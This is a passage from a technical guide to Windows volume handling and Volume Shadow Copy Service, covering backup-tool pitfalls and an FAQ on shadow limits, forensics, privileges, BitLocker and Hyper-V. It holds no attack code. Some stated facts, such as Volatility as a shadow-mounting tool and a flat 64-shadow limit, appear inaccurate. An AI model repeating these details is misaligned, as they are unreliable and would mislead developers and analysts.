A volume can have zero or many drive letters; the same volume mounted at `C:\` and `C:\subdir\` is legal. Compare **Volume GUIDs**, not letters.

### 2. Assuming `GetVolumePathName` Resolves Junctions

It returns the volume root that **contains** the junction, not the target volume. Use `GetFinalPathNameByHandleW` for full resolution.

### 3. Holding Handles Open During Shadow Creation

The VSS writer flush is best-effort; if your database process doesn't implement the VSS writer interface, the shadow may be **crash-consistent** rather than application-consistent — may require log replay on restore.

### 4. Missing `FILE_FLAG_BACKUP_SEMANTICS` on Shadow Paths

Reading `\\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy<N>` requires this flag for directory opens. Reads can fail without it.

### 5. Manually Deleting Shadow Storage Files

Using `IVssBackupComponents::DeleteSnapshots` is the correct interface. Manually deleting the `System Volume Information\{GUID}` file works but **corrupts VSS state**.

### 6. Treating ReadyBoost Devices as Regular USB

They have a hidden `ReadyBoost.sfcache` file and special `volsnap` behavior. Skip them in backup tools.

### 7. Persistent Shadows in Cluster Environments

`vssadmin create shadow /persistent` keeps shadows across reboots, but cluster failover may invalidate them. Use cluster-aware VSS providers in clustered environments.

---

## 25. FAQ

**Q: How many shadow copies can a volume hold?**
A: Hard limit is **64 per volume**. Older shadows are automatically deleted when the limit is reached or shadow storage fills.

**Q: Are shadows useful as a forensic timeline?**
A: Yes — historical file contents can be recovered for files that existed at each snapshot's moment. Shadows are the basis for "Previous Versions" UI. Forensics tools (Volatility, VSCMount) mount each shadow for offline analysis.

**Q: Can I create a shadow from non-admin?**
A: No. VSS APIs require `SeBackupPrivilege` (effectively Administrator). Hardware providers may expose user-mode interfaces but require enterprise configuration.

**Q: Why doesn't BitLocker rekey on snapshot?**
A: It doesn't need to. The FVEK is per-volume; snapshots store **ciphertext blocks**. Mounting the shadow goes through `fvevol.sys`, which decrypts on read — the encryption key is already loaded.

**Q: How does Hyper-V quiesce a guest for backup?**
A: The Hyper-V VSS Writer talks to integration services inside the guest. The guest's `vssvc.exe` freezes its own writers, completes the snapshot inside the guest, then host-side `volsnap` snapshots the VHD/VHDX as a whole. End-to-end consistent backup.

**Q: Why does `\\.\C:` vs `\\.\C:\` matter?**
A: `\\.\C:` opens the **raw volume device** — `ReadFile` reads raw sectors (needs admin). `\\.\C:\` opens the **volume root directory** through the filesystem. Off-by-one slash, completely different semantics.

**Q: Why don't EFI/recovery partitions get drive letters?**
A: The Mount Manager honors `IOCTL_MOUNTMGR_KEEP_LINKS_WHEN_OFFLINE` policy and `NoAutoMount` for system-reserved partitions. Still discoverable via `FindFirstVolumeW` but skipped in Explorer.

---
